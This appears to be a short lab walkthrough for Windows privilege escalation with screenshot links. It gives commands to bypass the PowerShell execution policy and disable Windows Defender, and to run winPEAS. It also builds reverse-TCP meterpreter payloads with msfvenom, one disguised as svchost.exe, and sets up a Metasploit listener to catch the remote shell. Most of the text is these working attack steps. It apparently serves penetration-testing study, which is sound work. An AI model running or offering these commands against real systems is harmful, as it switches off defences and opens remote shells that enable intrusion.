1. with browser protection it is impossible to download the winpeas file therefore we copied it into a .txt doc in the downloads folder and saved it as a .ps1 to make it a script. 

move to your downloads file

2. to bypass the current user in the execution policy run
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser

3. Disable windows defender and run: ./winpeas.ps1 > ./output.txt
this will take a while and will leave an output.txt file in the same dir as your winpeas.ps1 file 

Output will look something like this 
<img width="466" height="322" alt="image" src="https://github.com/user-attachments/assets/1c93232a-4894-46fd-bc24-d7aa8ecd652b" />


4. 

screenshot of second winpeas 
<img width="515" height="356" alt="image" src="https://github.com/user-attachments/assets/59eda1f6-c182-44a4-85ac-ee9fc7a0d014" />

for msfvenom run the following code on your kali box:
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > svchost.exe


screenshot of correct output of msfvenom code

<img width="532" height="122" alt="image" src="https://github.com/user-attachments/assets/56f4f552-7a4f-48cb-ae0a-c101774b425d" />

next run the command for the windows on msfvenom 

msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe-service > missing.exe


<img width="464" height="145" alt="image" src="https://github.com/user-attachments/assets/1e0f2ab6-896c-4478-8841-977619c57db3" />


to run the metasploit software use the following commands to run and setup configure it 
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.0.17.44
set LPORT 4444
show options
run

